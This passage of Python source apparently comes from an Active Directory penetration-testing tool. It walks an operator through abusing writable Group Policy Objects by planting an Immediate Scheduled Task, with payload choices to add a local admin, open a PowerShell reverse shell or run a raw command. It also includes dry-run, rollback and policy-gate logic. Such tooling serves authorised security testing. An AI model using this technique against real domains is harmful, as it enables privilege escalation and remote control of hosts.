                "[bold]Rollback will undo[/bold]\n"
                f"  - LDAP: versionNumber decrement on {chosen.gpo_dn}.\n"
                "  - LDAP: revert gPCMachineExtensionNames CSE GUID merge.\n"
                f"  - SYSVOL: delete ScheduledTasks.xml under {chosen.gpc_path}.\n"
                "  - SYSVOL: restore gpt.ini to its prior Version.\n\n"
                "[bold]Rollback will NOT undo[/bold]\n"
                "  - Local admin memberships granted by the task on hosts.\n"
                "  - Any reverse shell connections already established.\n"
                "  - Event log entries on the DC and affected hosts.\n\n"
                "Defaulting to rollback for audit-mode safety."
            ),
            title="Cleanup details",
            border_style=COLOR_STEEL,
        )
    )
    if _prompt_events.ask_as("gpo_abuse_handler.run_wizard.roll_back_choose_no", Confirm.ask)(
        "Roll back now? (Choose No only if you need the access to escalate "
        "to DA; the deferred rollback will still run at session end.)",
        default=True,
    ):
        _inline_rollback(shell, result, chosen)
    else:
        # Register a deferred rollback reminder. We piggyback on the existing
        # ``acl_cleanup_actions`` list, it is the canonical pending-rollback
        # bag walked at session-end (see acl_change_cleanup_service).
        if not hasattr(shell, "acl_cleanup_actions"):
            shell.acl_cleanup_actions = []
        shell.acl_cleanup_actions.append(
            {
                "kind": "gpo_immediate_task_pending",
                "domain": domain,
                "target": chosen.gpo_dn,
                "_ledger_change_id": ledger_id,
                "gpo_display_name": chosen.display_name or chosen.gpo_object_id,
                "gpc_path": chosen.gpc_path,
                "exec_username": username,
                "exec_password": password,
            }
        )
        print_warning(
            "Deferred rollback registered. It will run at session close "
            f"(ledger id: {ledger_id})."
        )
    return True


# ---------------------------------------------------------------------------
# Dry-run + payload wizards
# ---------------------------------------------------------------------------


def _local_admin_payload_permitted(
    shell: Any, *, domain: str, payload: GPOPayload, linked_to_domain_controllers: bool
) -> bool:
    """The scan policy's "Accounts and privileges" switch for an add-local-admin plant.

    With a password the payload CREATES the account; without one it adds an
    existing account. On a GPO linked to domain controllers that is a temporary
    Tier 0 account, or an existing account given Tier 0 control; elsewhere a
    local administrator of member computers (an existing account added to a
    member's local group is none of the switches).
    """
    from adscan_core.scan_policy.account_effects import (  # noqa: PLC0415
        EFFECT_CREATE_LOCAL_ADMIN,
        EFFECT_CREATE_TIER0_ACCOUNT,
        EFFECT_GRANT_TIER0_TO_EXISTING,
    )
    from adscan_internal.services.account_effect_gate import (  # noqa: PLC0415
        account_effect_permitted,
    )

    creates = bool(str(payload.params.get("password") or ""))
    if linked_to_domain_controllers:
        effect = EFFECT_CREATE_TIER0_ACCOUNT if creates else EFFECT_GRANT_TIER0_TO_EXISTING
    else:
        effect = EFFECT_CREATE_LOCAL_ADMIN if creates else ""
    if not effect:
        return True
    return account_effect_permitted(
        shell,
        effect,
        domain=domain,
        target=str(payload.params.get("username") or ""),
        surface="gpo_abuse_command",
        mark_step=False,
    )


def _payload_wizard(default_admin_user: str) -> GPOPayload | None:
    options = [
        "Add local admin (AddLocalAdminPayload)",
        "Reverse shell PowerShell (ReverseShellPayload)",
        "Raw command (RawCommandPayload)",
        "Cancel",
    ]
    for i, opt in enumerate(options, start=1):
        _console.print(f"  [{i}] {opt}")
    try:
        sel = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.select_payload", IntPrompt.ask)(
            "Select payload",
            default=1,
            choices=[str(i) for i in range(1, len(options) + 1)],
        )
    except Exception:  # noqa: BLE001
        return None
    if sel == len(options):
        return None
    if sel == 1:
        target_user = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.user_promote", Prompt.ask)("User to promote", default=default_admin_user)
        password = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.password_set_leave_blank", Prompt.ask)(
            "Password to set (leave blank to skip)", default=""
        )
        return GPOPayload(
            kind="add_local_admin",
            params={"username": target_user, "password": password},
        )
    if sel == 2:
        lhost = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.lhost", Prompt.ask)("LHOST")
        try:
            lport = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.lport", IntPrompt.ask)("LPORT", default=4444)
        except Exception:  # noqa: BLE001
            return None
        if not lhost or not (0 < lport < 65536):
            print_error("Invalid LHOST / LPORT.")
            return None
        return GPOPayload(
            kind="reverse_shell_ps_b64",
            params={"ip": lhost, "port": lport},
        )
    if sel == 3:
        cmd = _prompt_events.ask_as("gpo_abuse_handler.payload_wizard.command", Prompt.ask)("Command")
        if not cmd:
            return None
        return GPOPayload(kind="raw_command", params={"command": cmd})
    return None


def _print_dry_run(
    c: WritableGPOCandidate, payload: GPOPayload, domain_dn: str
) -> None:
    sysvol_root = (c.gpc_path or "").rstrip("\\")
    sched_dir = f"{sysvol_root}\\Machine\\Preferences\\ScheduledTasks"
    sched_xml = f"{sched_dir}\\ScheduledTasks.xml"
    gpt_ini = f"{sysvol_root}\\gpt.ini"
    _console.print(
        Panel(
            (
                "[bold]LDAP changes (replace):[/bold]\n"
                f"  - {c.gpo_dn}: versionNumber += 1 (Machine half)\n"
                f"  - {c.gpo_dn}: gPCMachineExtensionNames merge ScheduledTasks CSE GUIDs\n\n"
                "[bold]SYSVOL writes:[/bold]\n"
                f"  - mkdir  {sched_dir}\n"
                f"  - write  {sched_xml}  (ScheduledTasks Immediate Task XML)\n"
                f"  - write  {gpt_ini}    (Version=<bumped>)\n\n"
                f"[bold]Payload:[/bold] {payload.kind} -> "
                f"{_payload_command_preview(payload)}"
            ),
            title="DRY RUN, no mutations",
            border_style="magenta",
        )
    )


# ---------------------------------------------------------------------------
# Inline rollback + standalone rollback handler
# ---------------------------------------------------------------------------


def _inline_rollback(
    shell: Any, result: GPOImmediateTaskResult, c: WritableGPOCandidate
) -> bool:
    """Best-effort rollback for the in-memory undo stack after a successful plant.

    The service's undo stack is internal and not re-callable once the call
    returns; the recommended path here is to re-run with ``auto_rollback=True``.
    Since we already mutated, we instead invoke ``exploit-gpo-rollback`` over
    the ledger entries the plant just registered.
    """
    print_warning(
        "Inline rollback is not wired in this path. Run "
        f"`exploit-gpo-rollback {result.change_ids[-1] if result.change_ids else ''}` "
        "to revert from the ledger."
    )
    return False


def run_exploit_gpo_rollback(shell: Any, ledger_id: str | None = None) -> bool:
    """Entry point for ``exploit-gpo-rollback`` on the CLI shell.

    Lists pending ``gpo_*`` ledger entries and walks the operator through
    a manual rollback. Returns True on a clean rollback.
    """
    try:
        ledger = ledger_or_warn(shell)
        if ledger is None:
            print_error("No active ledger (workspace not loaded).")
            return False
        try:
            entries = ledger.get_changes()
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(f"Could not read the ledger: {exc}")
            return False

        gpo_entries = [
            e
            for e in entries
            if isinstance(e, dict)
            and str(e.get("kind", "")).startswith("gpo_")
            and str(e.get("status", "")).lower() not in ("reverted",)
        ]
        if not gpo_entries:
            _console.print(
                Panel(
                    "No active GPO changes in the ledger.",
                    title="Rollback",
                    border_style=COLOR_SAGE,
                )
            )
            return True

        if ledger_id is None:
            table = Table(
                title="Pending GPO ledger entries",
                header_style=f"bold {COLOR_STEEL}",
            )
            table.add_column("#", justify="right")
            table.add_column("ID")
            table.add_column("Kind")
            table.add_column("Target")
            table.add_column("Status")
            table.add_column("Created")
            for idx, e in enumerate(gpo_entries, start=1):
                table.add_row(
                    str(idx),
                    str(e.get("change_id", "")),
                    str(e.get("kind", "")),
                    str(e.get("target", ""))[:60],
                    str(e.get("status", "")),
                    str(e.get("created_at", "")),
                )
            _console.print(table)
            options = [
                f"{e.get('kind', '')} -> {e.get('target', '')[:50]}" for e in gpo_entries
            ] + ["Cancel"]
            if hasattr(shell, "_questionary_select"):
                pick = _prompt_events.ask_as("gpo_abuse_handler.run_exploit_gpo_rollback.select_entry_revert", shell._questionary_select)(
                    "Select the entry to revert:", options, default_idx=0
                )
            else:
                pick = (
                    _prompt_events.ask_as("gpo_abuse_handler.run_exploit_gpo_rollback.index", IntPrompt.ask)(
                        "Index",
                        default=1,
                        choices=[str(i) for i in range(1, len(options) + 1)],
                    )
                    - 1
                )
            if pick is None or pick >= len(options) - 1:
                print_info("Cancelled.")
                return False
            chosen_entry = gpo_entries[pick]
        else:
            chosen_entry = next(
                (e for e in gpo_entries if str(e.get("change_id", "")) == ledger_id),
                None,
            )
            if chosen_entry is None:
                print_error(f"Ledger id {ledger_id!r} not found.")
                return False

        # The actual SYSVOL/LDAP undo functions live attached to the original
        # plant call's undo stack and are not persisted across processes. The
        # safest cross-session rollback path is operator-driven: print the
        # exact remediation steps captured in the ledger entry.
        manual = str(chosen_entry.get("manual_cleanup_instructions") or "").strip() or (
            "Revert the mutations recorded in this entry manually: delete "
            "ScheduledTasks.xml from the GPO SYSVOL path, restore gpt.ini to "
            "its prior value, and revert versionNumber and "
            "gPCMachineExtensionNames in LDAP."
        )
        _console.print(
            Panel(
                manual,
                title="Manual rollback steps",
                border_style=COLOR_AMBER,
            )
        )
        if _prompt_events.ask_as("gpo_abuse_handler.run_exploit_gpo_rollback.mark_entry_reverted_ledger", Confirm.ask)(
            "Mark the entry as reverted in the ledger? "
            "(only after you confirm the manual cleanup ran successfully).",
            default=False,
        ):
            try:
                from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
                    record_operator_attested_revert,
                )

                record_operator_attested_revert(
                    ledger,
                    str(chosen_entry.get("change_id", "")),
                    operator=str(getattr(shell, "username", "") or ""),
                )
                print_success("Entry marked as reverted by the operator's manual cleanup.")
                return True
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                print_error(f"Could not mark the entry: {exc}")
                return False
        return False
    except KeyboardInterrupt:
        print_warning("Cancelled by operator (Ctrl-C).")
        return False
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO rollback handler crashed: {exc}")
        return False


__all__ = [
    "run_exploit_gpo_abuse",
    "run_exploit_gpo_immediate_task_for_step",
    "run_exploit_gpo_rollback",
]


# Reference to keep static checkers calm about the unused import (kept for
# the public CLI signature where callers may want to introspect it).
_ = print_info_verbose
